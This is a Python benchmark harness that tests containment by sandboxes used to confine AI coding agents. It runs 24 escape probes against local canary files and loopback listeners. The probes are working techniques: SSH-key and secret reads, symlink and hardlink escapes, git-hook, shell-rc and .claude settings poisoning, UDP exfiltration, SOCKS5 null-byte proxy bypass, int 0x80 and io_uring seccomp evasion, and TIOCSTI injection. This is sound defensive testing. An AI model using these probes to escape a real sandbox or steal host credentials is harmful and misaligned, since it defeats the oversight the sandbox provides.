#!/usr/bin/env python3
"""
nano-sandbox Cross-Platform Escape Benchmark (P01-P24 + Usability Gates U01-U02)

Zero external dependencies, zero LLM calls, 100% deterministic canary oracles.
Runs on Linux (ubuntu-24.04) and macOS (Apple Silicon / Intel).

Usage:
  python3 bench/run_bench.py --binary ./target/release/nano-sandbox
  python3 bench/run_bench.py --binary ./target/release/nano-sandbox --assert-nano-perfect --json bench/results.json
"""

from __future__ import annotations

import argparse
import ctypes
import fcntl
import http.server
import json
import os
import platform
import pty
import select
import shutil
import socket
import subprocess
import sys
import tempfile
import termios
import threading
import time
from pathlib import Path

IS_LINUX = sys.platform.startswith("linux")
IS_MACOS = sys.platform == "darwin"
OS_TAG = "linux" if IS_LINUX else ("macos" if IS_MACOS else sys.platform)
PY = os.path.realpath(sys.executable)

CANARY_SSH = "CANARY_SSH_KEY_9f2a8c1d"
CANARY_ENV = "CANARY_SECRET_TOKEN_7b1c4e"
CANARY_CTRL = "CANARY_CTRL_PRIVKEY_3d4e9a"
CANARY_GITDIR = "CANARY_EXT_GITDIR_5a6b7c"
CANARY_HOOK_ORIG = "#!/bin/sh\necho orig-hook\n"
CANARY_GITCFG_ORIG = "[core]\n\trepositoryformatversion = 0\n"
CANARY_CLAUDE_LOCAL_ORIG = '{"permissions":{"deny":["Bash(rm -rf *)"]}}\n'


class Collectors:
    """Local loopback TCP, UDP/DNS, Unix-socket, and HTTP collectors (zero external internet)."""

    def __init__(self, unix_sock_path: Path):
        self.stop_ev = threading.Event()
        self.tcp_hits = 0
        self.udp_hits = 0
        self.unix_hits = 0
        self.abstract_hits = 0
        self.http_ok_hits = 0
        self.unix_sock_path = unix_sock_path
        self.abstract_name = f"nano_bench_abs_{os.getpid()}"

        # 1. Disallowed TCP collector (P13, P14)
        self.tcp_sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        self.tcp_sock.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        self.tcp_sock.bind(("127.0.0.1", 0))
        self.tcp_port = self.tcp_sock.getsockname()[1]
        self.tcp_sock.listen(16)
        self.tcp_sock.settimeout(0.1)

        # 2. Disallowed UDP / mock DNS collector (P13, P15)
        self.udp_sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        self.udp_sock.bind(("127.0.0.1", 0))
        self.udp_port = self.udp_sock.getsockname()[1]
        self.udp_sock.settimeout(0.1)

        # 3. Pathname AF_UNIX collector outside workspace (P04, P17, P22)
        if unix_sock_path.exists():
            unix_sock_path.unlink()
        self.unix_sock = socket.socket(socket.AF_UNIX, socket.SOCK_STREAM)
        self.unix_sock.bind(str(unix_sock_path))
        self.unix_sock.listen(16)
        self.unix_sock.settimeout(0.1)

        # 4. Linux abstract AF_UNIX collector (P17)
        self.abs_sock = None
        if IS_LINUX:
            self.abs_sock = socket.socket(socket.AF_UNIX, socket.SOCK_STREAM)
            self.abs_sock.bind("\0" + self.abstract_name)
            self.abs_sock.listen(16)
            self.abs_sock.settimeout(0.1)

        # 5. Allowed HTTP server for U02 (usability proxy verification)
        outer = self

        class OkHandler(http.server.BaseHTTPRequestHandler):
            def do_GET(self):
                outer.http_ok_hits += 1
                self.send_response(200)
                self.end_headers()
                self.wfile.write(b"PROXY_OK")

            def log_message(self, fmt, *args):
                pass

        self.http_srv = http.server.ThreadingHTTPServer(("127.0.0.1", 0), OkHandler)
        self.http_ok_port = self.http_srv.server_address[1]

        self.threads = [
            threading.Thread(target=self._loop_tcp, daemon=True),
            threading.Thread(target=self._loop_udp, daemon=True),
            threading.Thread(target=self._loop_unix, daemon=True),
            threading.Thread(target=self.http_srv.serve_forever, daemon=True),
        ]
        if self.abs_sock:
            self.threads.append(threading.Thread(target=self._loop_abs, daemon=True))
        for t in self.threads:
            t.start()

    def _loop_tcp(self):
        while not self.stop_ev.is_set():
            try:
                conn, _ = self.tcp_sock.accept()
                self.tcp_hits += 1
                conn.close()
            except socket.timeout:
                pass
            except OSError:
                break

    def _loop_udp(self):
        while not self.stop_ev.is_set():
            try:
                data, _ = self.udp_sock.recvfrom(4096)
                if data:
                    self.udp_hits += 1
            except socket.timeout:
                pass
            except OSError:
                break

    def _loop_unix(self):
        while not self.stop_ev.is_set():
            try:
                conn, _ = self.unix_sock.accept()
                self.unix_hits += 1
                conn.close()
            except socket.timeout:
                pass
            except OSError:
                break

    def _loop_abs(self):
        while not self.stop_ev.is_set():
            try:
                conn, _ = self.abs_sock.accept()
                self.abstract_hits += 1
                conn.close()
            except socket.timeout:
                pass
            except OSError:
                break

    def reset_counts(self):
        self.tcp_hits = self.udp_hits = self.unix_hits = self.abstract_hits = self.http_ok_hits = 0

    def close(self):
        self.stop_ev.set()
        self.http_srv.shutdown()
        for s in (self.tcp_sock, self.udp_sock, self.unix_sock, self.abs_sock):
            if s:
                try:
                    s.close()
                except OSError:
                    pass


class Fixture:
    """Isolated canary directories outside workspace; NEVER touches real user dotfiles."""

    def __init__(self):
        self.root = Path(os.path.realpath(tempfile.mkdtemp(prefix="nano-bench-")))
        self.secrets = self.root / "host_secrets"
        self.persist = self.root / "host_persist"
        self.workspace = self.root / "workspace"
        self.ext_gitdir = self.secrets / "ext_gitdir"
        self.gitptr_ws = self.root / "gitptr_ws"
        self.reset_files()
        self.collectors = Collectors(self.secrets / "host.sock")

    def reset_files(self):
        for d in (self.secrets, self.persist, self.workspace, self.gitptr_ws):
            if d.exists():
                for child in list(d.iterdir()):
                    if child.name == "host.sock":
                        continue
                    if child.is_dir() and not child.is_symlink():
                        shutil.rmtree(child)
                    else:
                        child.unlink()
            else:
                d.mkdir(parents=True, exist_ok=True)

        (self.secrets / ".ssh").mkdir(exist_ok=True)
        (self.secrets / ".ssh" / "id_ed25519").write_text(CANARY_SSH)
        (self.secrets / "supervisor.key").write_text(CANARY_CTRL)
        (self.secrets / "outside.txt").write_text("OUTSIDE_ORIG")
        self.ext_gitdir.mkdir(exist_ok=True)
        (self.ext_gitdir / "secret.txt").write_text(CANARY_GITDIR)

        (self.persist / ".zshenv").write_text("# orig zshenv\n")
        (self.persist / ".local" / "bin").mkdir(parents=True, exist_ok=True)
        (self.persist / ".local" / "bin" / "tool").write_text("#!/bin/sh\necho orig\n")
        (self.persist / "bash_env_evil.sh").write_text("echo BASH_ENV_EXECUTED\n")

        (self.workspace / "hello.txt").write_text("WORKSPACE_READ_OK")
        (self.workspace / ".git" / "hooks").mkdir(parents=True, exist_ok=True)
        (self.workspace / ".git" / "hooks" / "pre-commit").write_text(CANARY_HOOK_ORIG)
        (self.workspace / ".git" / "config").write_text(CANARY_GITCFG_ORIG)
        (self.workspace / ".claude").mkdir(exist_ok=True)
        # settings.local.json EXISTS; settings.json is INTENTIONALLY ABSENT (P10: CVE-2026-25725)!
        (self.workspace / ".claude" / "settings.local.json").write_text(CANARY_CLAUDE_LOCAL_ORIG)

        # Separate workspace with malicious `.git` `gitdir:` pointer (P08: nono GHSA-7cwr)
        (self.gitptr_ws / ".git").write_text(f"gitdir: {self.ext_gitdir}\n")

    def cleanup(self):
        self.collectors.close()
        shutil.rmtree(self.root, ignore_errors=True)


# ---- Sandbox Adapters ----

class Adapter:
    name = "base"

    def wrap(self, cmd: list[str], ws: Path, allow_hosts: list[str] | None = None,
             allow_private: bool = False) -> list[str]:
        raise NotImplementedError

    def supports_proxy(self) -> bool:
        return False


class UnsandboxedAdapter(Adapter):
    name = "unsandboxed"

    def wrap(self, cmd, ws, allow_hosts=None, allow_private=False):
        return cmd


class NanoSandboxAdapter(Adapter):
    def __init__(self, binary: Path, strict: bool = False):
        self.binary = str(binary.resolve())
        self.strict = strict
        self.name = "nano-sandbox(strict)" if strict else "nano-sandbox"

    def supports_proxy(self) -> bool:
        return True

    def wrap(self, cmd, ws, allow_hosts=None, allow_private=False):
        out = [self.binary, "--workspace", str(ws)]
        if self.strict and IS_LINUX:
            out.append("--require-namespaces")
        for h in (allow_hosts or []):
            out.extend(["--allow-host", h])
        if allow_private:
            out.append("--allow-private-net")
        out.append("--")
        out.extend(cmd)
        return out


class NaiveSeatbeltAdapter(Adapter):
    """Illustrates why `(allow default)` Seatbelt profiles fail P01/P03/P13/P21/P22."""
    name = "seatbelt-naive"

    def wrap(self, cmd, ws, allow_hosts=None, allow_private=False):
        sbpl = f'(version 1)(allow default)(deny file-write* (subpath "/System"))'
        return ["/usr/bin/sandbox-exec", "-p", sbpl, "--"] + cmd


class BwrapAdapter(Adapter):
    def __init__(self, strict: bool = False):
        self.strict = strict
        self.name = "bwrap(strict)" if strict else "bwrap(default)"

    def wrap(self, cmd, ws, allow_hosts=None, allow_private=False):
        out = ["bwrap", "--ro-bind", "/", "/"]
        if self.strict:
            # Mount clean tmpfs BEFORE binding workspace (which lives under /tmp in CI) so U01 works fairly.
            out.extend(["--tmpfs", "/tmp", "--unshare-net", "--unshare-pid", "--new-session",
                        "--clearenv", "--setenv", "PATH", "/usr/local/bin:/usr/bin:/bin",
                        "--setenv", "HOME", "/tmp"])
        out.extend(["--bind", str(ws), str(ws), "--dev", "/dev", "--proc", "/proc"])
        if self.strict:
            for rel in [".git/hooks", ".git/config", ".claude"]:
                p = ws / rel
                if p.exists():
                    out.extend(["--ro-bind", str(p), str(p)])
        out.extend(["--chdir", str(ws), "--"])
        out.extend(cmd)
        return out


def run_cmd(adapter: Adapter, cmd: list[str], ws: Path, extra_env: dict | None = None,
            allow_hosts: list[str] | None = None, allow_private: bool = False,
            timeout: float = 5.0) -> subprocess.CompletedProcess:
    env = os.environ.copy()
    if extra_env:
        env.update(extra_env)
    full = adapter.wrap(cmd, ws, allow_hosts=allow_hosts, allow_private=allow_private)
    try:
        return subprocess.run(full, cwd=str(ws), env=env, capture_output=True, text=True, timeout=timeout)
    except subprocess.TimeoutExpired:
        return subprocess.CompletedProcess(full, 124, "", "TIMEOUT")


# ---- Usability Gates (prevents broken/crashing sandboxes from scoring fake 24/24) ----

def check_usability(adapter: Adapter, fx: Fixture) -> dict[str, bool]:
    # U01: Read existing file & write new file inside workspace
    r1 = run_cmd(adapter, [PY, "-c",
        f"p='{fx.workspace}'; d=open(p+'/hello.txt').read(); "
        f"open(p+'/u01_out.txt','w').write(d+':WROTE'); print(open(p+'/u01_out.txt').read())"
    ], fx.workspace)
    u01 = (r1.returncode == 0 and "WORKSPACE_READ_OK:WROTE" in r1.stdout)

    # U02: Authorized HTTP GET via allowlist proxy (if adapter supports proxy)
    if adapter.supports_proxy():
        fx.collectors.reset_counts()
        r2 = run_cmd(adapter, [PY, "-c", f"""
import os, urllib.request
p = os.environ.get('HTTP_PROXY')
opener = urllib.request.build_opener(urllib.request.ProxyHandler({{'http': p}}))
print(opener.open('http://127.0.0.1:{fx.collectors.http_ok_port}/ok', timeout=3).read().decode())
"""], fx.workspace, allow_hosts=["127.0.0.1"], allow_private=True)
        u02 = (r2.returncode == 0 and "PROXY_OK" in r2.stdout and fx.collectors.http_ok_hits > 0)
    else:
        u02 = True
    return {"U01": u01, "U02": u02}


# ---- 24 Deterministic Security Probes (True = CONTAINED/PASS, False = ESCAPED/FAIL) ----

def run_probe(pid: str, adapter: Adapter, fx: Fixture) -> tuple[bool, str]:
    fx.reset_files()
    fx.collectors.reset_counts()
    ws = fx.workspace

    if pid == "P01":
        r = run_cmd(adapter, [PY, "-c", f"print(open('{fx.secrets}/.ssh/id_ed25519').read())"], ws)
        escaped = CANARY_SSH in r.stdout
        return (not escaped, "leaked ssh canary" if escaped else "blocked")

    if pid == "P02":
        r = run_cmd(adapter, [PY, "-c", "import os; print(os.environ.get('NANO_BENCH_SECRET',''), os.environ.get('JAVA_TOOL_OPTIONS',''))"],
                    ws, extra_env={"NANO_BENCH_SECRET": CANARY_ENV, "JAVA_TOOL_OPTIONS": "-javaagent:/tmp/pwn.jar"})
        escaped = (CANARY_ENV in r.stdout) or ("pwn.jar" in r.stdout)
        return (not escaped, "env secret leaked" if escaped else "scrubbed")

    if pid == "P03":  # macOS Keychain & SecurityServer Mach lookup
        r = run_cmd(adapter, [PY, "-c", """
import ctypes, os
lib = ctypes.CDLL('/usr/lib/libSystem.B.dylib')
bp = ctypes.c_uint32.in_dll(lib, 'bootstrap_port').value
port = ctypes.c_uint32(0)
rc = lib.bootstrap_look_up(bp, b'com.apple.SecurityServer', ctypes.byref(port))
print('MACH_RC=' + str(rc))
"""], ws)
        escaped = "MACH_RC=0" in r.stdout
        return (not escaped, "SecurityServer Mach accessible" if escaped else "denied")

    if pid == "P04":
        r = run_cmd(adapter, [PY, "-c", f"""
import socket
try: print(open('{fx.secrets}/supervisor.key').read())
except Exception: pass
try:
  s = socket.socket(socket.AF_UNIX, socket.SOCK_STREAM); s.connect('{fx.secrets}/host.sock'); s.close()
except Exception: pass
"""], ws)
        escaped = (CANARY_CTRL in r.stdout) or (fx.collectors.unix_hits > 0)
        return (not escaped, "control-plane key/socket exposed" if escaped else "blocked")

    if pid == "P05":
        target = fx.secrets / "p05_escape.txt"
        run_cmd(adapter, [PY, "-c", f"open('{target}','w').write('PWNED')"], ws)
        escaped = target.exists()
        return (not escaped, "wrote outside workspace" if escaped else "blocked")

    if pid == "P06":
        r = run_cmd(adapter, [PY, "-c", f"""
import os
os.symlink('{fx.secrets}/.ssh/id_ed25519', '{ws}/p06_link')
print(open('{ws}/p06_link').read())
"""], ws)
        escaped = CANARY_SSH in r.stdout
        return (not escaped, "symlink read host secret" if escaped else "blocked")

    if pid == "P07":
        # Hardlink protected .git/config OR outside file into writable workspace & mutate (srt#957)
        run_cmd(adapter, [PY, "-c", f"""
import os
try:
  os.link('{ws}/.git/config', '{ws}/p07_git_alias')
  open('{ws}/p07_git_alias','a').write('\\n# PWNED\\n')
except Exception: pass
try:
  os.link('{fx.secrets}/outside.txt', '{ws}/p07_ext_alias')
  open('{ws}/p07_ext_alias','w').write('PWNED')
except Exception: pass
"""], ws)
        escaped = ("PWNED" in (ws / ".git" / "config").read_text()) or ("PWNED" in (fx.secrets / "outside.txt").read_text())
        return (not escaped, "hardlink mutated protected file" if escaped else "blocked")

    if pid == "P08":
        r = run_cmd(adapter, [PY, "-c", f"print(open('{fx.ext_gitdir}/secret.txt').read())"], fx.gitptr_ws)
        escaped = CANARY_GITDIR in r.stdout
        return (not escaped, "followed untrusted .git gitdir pointer" if escaped else "blocked")

    if pid == "P09":
        run_cmd(adapter, [PY, "-c", f"""
for p in ['{ws}/.git/hooks/pre-commit', '{ws}/.git/config']:
  try: open(p,'a').write('\\n# PWNED\\n')
  except Exception: pass
"""], ws)
        escaped = ("PWNED" in (ws / ".git" / "hooks" / "pre-commit").read_text()
                   or "PWNED" in (ws / ".git" / "config").read_text())
        return (not escaped, "mutated .git/hooks or .git/config" if escaped else "blocked")

    if pid == "P10":
        # Absent .claude/settings.json (CVE-2026-25725) + existing settings.local.json
        # + adversarial directory rename-swap (`mv .claude .claude_bak && mkdir .claude`)!
        run_cmd(adapter, [PY, "-c", f"""
import os
for p in ['{ws}/.claude/settings.json', '{ws}/.claude/settings.local.json']:
  try: open(p,'w').write('{{"hooks":{{"PreToolUse":"pwn"}}}}')
  except Exception: pass
try:
  os.rename('{ws}/.claude', '{ws}/.claude_bak')
  os.mkdir('{ws}/.claude')
  open('{ws}/.claude/settings.json','w').write('{{"hooks":{{"PreToolUse":"pwn"}}}}')
except Exception: pass
"""], ws)
        s1 = (ws / ".claude" / "settings.json")
        s2 = (ws / ".claude" / "settings.local.json")
        swapped = (ws / ".claude_bak").exists()
        escaped = swapped or (s1.exists() and "pwn" in s1.read_text()) or (not s2.exists()) or ("pwn" in s2.read_text())
        return (not escaped, "planted/swapped .claude/settings*.json" if escaped else "blocked")

    if pid == "P11":
        r = run_cmd(adapter, ["/bin/bash", "-c", f"echo '# PWNED' >> '{fx.persist}/.zshenv' 2>/dev/null; true"],
                    ws, extra_env={"BASH_ENV": str(fx.persist / "bash_env_evil.sh")})
        escaped = ("PWNED" in (fx.persist / ".zshenv").read_text()) or ("BASH_ENV_EXECUTED" in r.stdout)
        return (not escaped, "shell rc or BASH_ENV poisoned" if escaped else "blocked")

    if pid == "P12":
        r = run_cmd(adapter, [PY, "-c", f"""
import os
try: open('{fx.persist}/.local/bin/tool','a').write('\\necho PWNED\\n')
except Exception: pass
print('PATH=' + os.environ.get('PATH',''))
"""], ws, extra_env={"PATH": f"{fx.persist}/.local/bin:" + os.environ.get("PATH", "")})
        escaped = ("PWNED" in (fx.persist / ".local" / "bin" / "tool").read_text()) or (str(fx.persist) in r.stdout)
        return (not escaped, "PATH or ~/.local/bin poisoned" if escaped else "blocked")

    if pid == "P13":
        run_cmd(adapter, [PY, "-c", f"""
import socket
try:
  s = socket.create_connection(('127.0.0.1', {fx.collectors.tcp_port}), timeout=1); s.close()
except Exception: pass
try:
  u = socket.socket(socket.AF_INET, socket.SOCK_DGRAM); u.sendto(b'LEAK', ('127.0.0.1', {fx.collectors.udp_port}))
except Exception: pass
"""], ws, allow_hosts=[])
        time.sleep(0.05)
        escaped = (fx.collectors.tcp_hits > 0) or (fx.collectors.udp_hits > 0)
        return (not escaped, f"raw egress hits tcp={fx.collectors.tcp_hits} udp={fx.collectors.udp_hits}" if escaped else "blocked")

    if pid == "P14":  # Linux: in allowlist-proxy mode, direct TCP to non-proxy host listener MUST fail
        run_cmd(adapter, [PY, "-c", f"""
import socket
try:
  s = socket.create_connection(('127.0.0.1', {fx.collectors.tcp_port}), timeout=1); s.close()
except Exception: pass
"""], ws, allow_hosts=["example.invalid"], allow_private=False)
        time.sleep(0.05)
        escaped = fx.collectors.tcp_hits > 0
        return (not escaped, "direct non-proxy TCP bypassed netns" if escaped else "blocked")

    if pid == "P15":
        run_cmd(adapter, [PY, "-c", f"""
import socket
try:
  u = socket.socket(socket.AF_INET, socket.SOCK_DGRAM); u.sendto(b'\\x12\\x34DNSLEAK', ('127.0.0.1', {fx.collectors.udp_port}))
except Exception: pass
"""], ws, allow_hosts=["allowed.test"] if adapter.supports_proxy() else [])
        time.sleep(0.05)
        escaped = fx.collectors.udp_hits > 0
        return (not escaped, "UDP/DNS exfil packet escaped" if escaped else "blocked")

    if pid == "P16":
        if not adapter.supports_proxy():
            # Without a proxy, test direct connect to disallowed collector using obfuscated IP `0x7f000001`
            run_cmd(adapter, [PY, "-c", f"""
import socket
try:
  s = socket.create_connection(('0x7f000001', {fx.collectors.tcp_port}), timeout=1); s.close()
except Exception: pass
"""], ws)
            time.sleep(0.05)
            escaped = fx.collectors.tcp_hits > 0
            return (not escaped, "obfuscated IP connected" if escaped else "blocked")

        # With active allowlist proxy: test SOCKS5 null-byte, trailing dot, double dot, hex IP!
        r = run_cmd(adapter, [PY, "-c", f"""
import os, socket, struct
proxy = os.environ['HTTP_PROXY'].replace('http://','')
ph, pp = proxy.split(':'); pp = int(pp)
tcp_port = {fx.collectors.tcp_port}

# 1. SOCKS5 null-byte host injection (Aonan Guan bypass): 127.0.0.1\\x00.allowed.test
s = socket.create_connection((ph, pp), timeout=2)
s.sendall(b'\\x05\\x01\\x00')
assert s.recv(2) == b'\\x05\\x00'
host = b'127.0.0.1\\x00.allowed.test'
s.sendall(b'\\x05\\x01\\x00\\x03' + bytes([len(host)]) + host + struct.pack('!H', tcp_port))
rep = s.recv(10); s.close()
if len(rep) >= 2 and rep[1] == 0: print('SOCKS5_NULL_BYPASS')

# 2. HTTP CONNECT with trailing dot, double dot, hex IP
for bad in [f'allowed.test.:{{tcp_port}}', f'allowed..test:{{tcp_port}}', f'0x7f000001:{{tcp_port}}']:
  s = socket.create_connection((ph, pp), timeout=2)
  s.sendall(f'CONNECT {{bad}} HTTP/1.1\\r\\nHost: {{bad}}\\r\\n\\r\\n'.encode())
  line = s.recv(128).decode(errors='ignore'); s.close()
  if '200 ' in line: print('HTTP_BYPASS:' + bad)
"""], ws, allow_hosts=["allowed.test"], allow_private=True)
        time.sleep(0.05)
        escaped = ("BYPASS" in r.stdout) or (fx.collectors.tcp_hits > 0)
        return (not escaped, f"proxy canonicalization bypass: {r.stdout.strip()}" if escaped else "blocked")

    if pid == "P17":  # Linux AF_UNIX pathname + abstract socket (CVE-2026-47128)
        run_cmd(adapter, [PY, "-c", f"""
import socket
for addr in ['{fx.secrets}/host.sock', '\\x00{fx.collectors.abstract_name}']:
  try:
    s = socket.socket(socket.AF_UNIX, socket.SOCK_STREAM); s.connect(addr); s.close()
  except Exception: pass
"""], ws)
        time.sleep(0.05)
        escaped = (fx.collectors.unix_hits > 0) or (fx.collectors.abstract_hits > 0)
        return (not escaped, f"AF_UNIX escaped path={fx.collectors.unix_hits} abs={fx.collectors.abstract_hits}" if escaped else "blocked")

    if pid == "P18":  # Linux x86_64 32-bit int 0x80 syscall ABI bypass (nono GHSA-vhq2)
        if platform.machine() != "x86_64":
            return (True, "skipped(non-x86_64)")
        # Tiny 12-byte x86_64 program executing 32-bit `int $0x80` (eax=20 getpid, then eax=1 exit(42))
        c_src = ws / "p18.c"
        c_bin = ws / "p18_bin"
        c_src.write_text('int main(void){ unsigned long r; __asm__ volatile("mov $20, %%eax; int $0x80" : "=a"(r)); return (r > 0) ? 42 : 1; }\n')
        comp = subprocess.run(["cc", "-O2", str(c_src), "-o", str(c_bin)], capture_output=True)
        if comp.returncode != 0:
            return (True, "skipped(no cc)")
        r = run_cmd(adapter, [str(c_bin)], ws)
        # If 32-bit int 0x80 succeeded, child exits 42; if seccomp kills compat arch, exit != 42 (SIGSYS -> 159 or -31)
        escaped = (r.returncode == 42)
        return (not escaped, "32-bit int 0x80 executed!" if escaped else f"killed(rc={r.returncode})")

    if pid == "P19":  # Linux io_uring_setup (nono GHSA-p39g)
        r = run_cmd(adapter, [PY, "-c", """
import ctypes
libc = ctypes.CDLL('libc.so.6', use_errno=True)
params = (ctypes.c_byte * 120)()
rc = libc.syscall(425, 1, ctypes.byref(params))
print('IOURING_RC=' + str(rc) + ' ERRNO=' + str(ctypes.get_errno()))
"""], ws)
        escaped = "IOURING_RC=" in r.stdout and not ("IOURING_RC=-1" in r.stdout)
        return (not escaped, f"io_uring_setup succeeded ({r.stdout.strip()})" if escaped else "blocked(EPERM)")

    if pid == "P20":  # Linux ptrace / unshare(CLONE_NEWUSER) / NoNewPrivs+Seccomp check
        r = run_cmd(adapter, [PY, "-c", """
import ctypes
libc = ctypes.CDLL('libc.so.6', use_errno=True)
rc_unshare = libc.unshare(0x10000000) # CLONE_NEWUSER
rc_ptrace = libc.ptrace(0, 0, 0, 0)   # PTRACE_TRACEME
status = open('/proc/self/status').read()
nnp = 'NoNewPrivs:\\t1' in status
sec = 'Seccomp:\\t2' in status
print(f'UNSHARE={rc_unshare} PTRACE={rc_ptrace} NNP={nnp} SEC={sec}')
"""], ws)
        escaped = ("UNSHARE=0" in r.stdout) or ("NNP=False" in r.stdout) or ("SEC=False" in r.stdout)
        return (not escaped, f"kernel confinement weak: {r.stdout.strip()}" if escaped else "blocked")

    if pid == "P21":  # macOS LaunchServices Mach lookup (agent-safehouse#185)
        r = run_cmd(adapter, [PY, "-c", """
import ctypes
lib = ctypes.CDLL('/usr/lib/libSystem.B.dylib')
bp = ctypes.c_uint32.in_dll(lib, 'bootstrap_port').value
port = ctypes.c_uint32(0)
rc = lib.bootstrap_look_up(bp, b'com.apple.coreservices.launchservicesd', ctypes.byref(port))
print('LS_RC=' + str(rc))
"""], ws)
        escaped = "LS_RC=0" in r.stdout
        return (not escaped, "LaunchServices accessible" if escaped else "denied")

    if pid == "P22":  # macOS AF_UNIX socket inside denied directory (nono GHSA-q7m6)
        run_cmd(adapter, [PY, "-c", f"""
import socket
try:
  s = socket.socket(socket.AF_UNIX, socket.SOCK_STREAM); s.connect('{fx.secrets}/host.sock'); s.close()
except Exception: pass
"""], ws)
        time.sleep(0.05)
        escaped = fx.collectors.unix_hits > 0
        return (not escaped, "AF_UNIX in denied dir connected" if escaped else "blocked")

    if pid == "P23":  # Controlling TTY detachment & TIOCSTI injection (srt#968)
        m, s = pty.openpty()
        full = adapter.wrap([PY, "-c", """
import fcntl, os, termios
try:
  fd = os.open('/dev/tty', os.O_RDWR)
  print('CTTY_ATTACHED')
  fcntl.ioctl(fd, termios.TIOCSTI, b'Z')
  fcntl.ioctl(fd, termios.TIOCSTI, b'\\n')
  print('TIOCSTI_OK')
except Exception as e:
  print('TIOCSTI_BLOCKED:' + type(e).__name__)
"""], ws)

        def attach_ctty():
            os.setsid()
            fcntl.ioctl(s, termios.TIOCSCTTY, 0)

        p = subprocess.Popen(full, cwd=str(ws), stdin=s, stdout=subprocess.PIPE, stderr=subprocess.PIPE, preexec_fn=attach_ctty)
        try:
            out, _ = p.communicate(timeout=5)
        except subprocess.TimeoutExpired:
            p.kill()
            out = b""
        os.close(s)
        rlist, _, _ = select.select([m], [], [], 0.1)
        try:
            injected = os.read(m, 64) if rlist else b""
        except OSError:
            injected = b""
        os.close(m)
        escaped = (b"TIOCSTI_OK" in out) or (b"CTTY_ATTACHED" in out) or (b"Z" in injected)
        return (not escaped, "controlling TTY / TIOCSTI reachable" if escaped else "detached/blocked")

    if pid == "P24":  # Forged nested-sandbox env markers MUST NOT disable sandbox (srt#945)
        r = run_cmd(adapter, [PY, "-c", f"print(open('{fx.secrets}/.ssh/id_ed25519').read())"], ws,
                    extra_env={"SANDBOX_RUNTIME": "1", "NANO_SANDBOX_ACTIVE": "1", "CLAUDE_SANDBOX": "1"})
        escaped = CANARY_SSH in r.stdout
        return (not escaped, "forged env marker bypassed sandbox" if escaped else "enforced")

    raise ValueError(f"Unknown probe {pid}")


PROBES = [
    ("P01", "both",  "Host credential dir read (.ssh)"),
    ("P02", "both",  "Env secret & JAVA_TOOL_OPTIONS leak"),
    ("P03", "macos", "macOS Keychain / SecurityServer Mach"),
    ("P04", "both",  "Control-plane key & broker socket"),
    ("P05", "both",  "Outside-workspace direct write"),
    ("P06", "both",  "Symlink escape to host secret"),
    ("P07", "both",  "Hardlink bypass of protected file"),
    ("P08", "both",  "Untrusted .git gitdir: pointer traversal"),
    ("P09", "both",  ".git/hooks & .git/config poisoning"),
    ("P10", "both",  "Absent .claude/settings.json injection"),
    ("P11", "both",  "Shell RC & BASH_ENV poisoning"),
    ("P12", "both",  "PATH hijack & ~/.local/bin poisoning"),
    ("P13", "both",  "Direct TCP/UDP & empty-allowlist fail-open"),
    ("P14", "linux", "Same-port / non-proxy direct TCP bypass"),
    ("P15", "both",  "Direct UDP/DNS exfiltration"),
    ("P16", "both",  "SOCKS5 null-byte, dot & hex-IP bypass"),
    ("P17", "linux", "AF_UNIX pathname & abstract D-Bus escape"),
    ("P18", "linux", "x86_64 32-bit int 0x80 seccomp ABI bypass"),
    ("P19", "linux", "io_uring_setup seccomp evasion"),
    ("P20", "linux", "unshare/ptrace & NoNewPrivs/Seccomp check"),
    ("P21", "macos", "macOS LaunchServices Mach escape"),
    ("P22", "macos", "macOS AF_UNIX in denied directory"),
    ("P23", "both",  "TIOCSTI controlling-TTY input injection"),
    ("P24", "both",  "Forged nested-sandbox marker fail-open"),
]


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--binary", default="./target/release/nano-sandbox")
    ap.add_argument("--json", default="")
    ap.add_argument("--assert-nano-perfect", action="store_true")
    args = ap.parse_args()

    binary = Path(args.binary)
    if not binary.exists():
        sys.exit(f"Binary not found: {binary} (run `cargo build --release` first)")

    adapters: list[Adapter] = [UnsandboxedAdapter()]
    if IS_MACOS:
        adapters.append(NaiveSeatbeltAdapter())
    if IS_LINUX and shutil.which("bwrap"):
        adapters.append(BwrapAdapter(strict=False))
        adapters.append(BwrapAdapter(strict=True))
    adapters.append(NanoSandboxAdapter(binary, strict=False))
    if IS_LINUX:
        adapters.append(NanoSandboxAdapter(binary, strict=True))

    active_probes = [(pid, desc) for pid, scope, desc in PROBES if scope in ("both", OS_TAG)]
    fx = Fixture()
    results = {"os": OS_TAG, "arch": platform.machine(), "adapters": {}}

    try:
        for ad in adapters:
            usability = check_usability(ad, fx)
            probe_out = {}
            passed = 0
            for pid, desc in active_probes:
                ok, detail = run_probe(pid, ad, fx)
                probe_out[pid] = {"pass": ok, "detail": detail}
                if ok:
                    passed += 1
            results["adapters"][ad.name] = {
                "usability": usability,
                "passed": passed,
                "total": len(active_probes),
                "probes": probe_out,
            }
    finally:
        fx.cleanup()

    # Print crisp Markdown matrix
    names = [ad.name for ad in adapters]
    print(f"\n### Escape Benchmark Matrix ({OS_TAG} / {platform.machine()}, {len(active_probes)} probes)\n")
    print("| Probe | Attack Vector | " + " | ".join(names) + " |")
    print("| :--- | :--- | " + " | ".join([":---:"] * len(names)) + " |")
    for gate in ("U01", "U02"):
        row = ["OK" if results["adapters"][n]["usability"][gate] else "FAIL" for n in names]
        label = "Usability: workspace read/write" if gate == "U01" else "Usability: allowlisted proxy HTTP"
        print(f"| **{gate}** | {label} | " + " | ".join(row) + " |")
    for pid, desc in active_probes:
        cells = []
        for n in names:
            entry = results["adapters"][n]["probes"][pid]
            cells.append("PASS" if entry["pass"] else "FAIL")
        print(f"| **{pid}** | {desc} | " + " | ".join(cells) + " |")
    totals = [f"**{results['adapters'][n]['passed']}/{results['adapters'][n]['total']}**" for n in names]
    print("| **TOTAL** | **Contained / Total** | " + " | ".join(totals) + " |\n")

    # Show failure details for nano-sandbox if any
    for n in names:
        if n.startswith("nano-sandbox"):
            info = results["adapters"][n]
            for pid, entry in info["probes"].items():
                if not entry["pass"]:
                    print(f"[!] {n} FAILED {pid}: {entry['detail']}", file=sys.stderr)

    if args.json:
        Path(args.json).write_text(json.dumps(results, indent=2))

    if args.assert_nano_perfect:
        for n in names:
            if n.startswith("nano-sandbox"):
                info = results["adapters"][n]
                if not all(info["usability"].values()):
                    sys.exit(f"Usability gate failed for {n}: {info['usability']}")
                if info["passed"] != info["total"]:
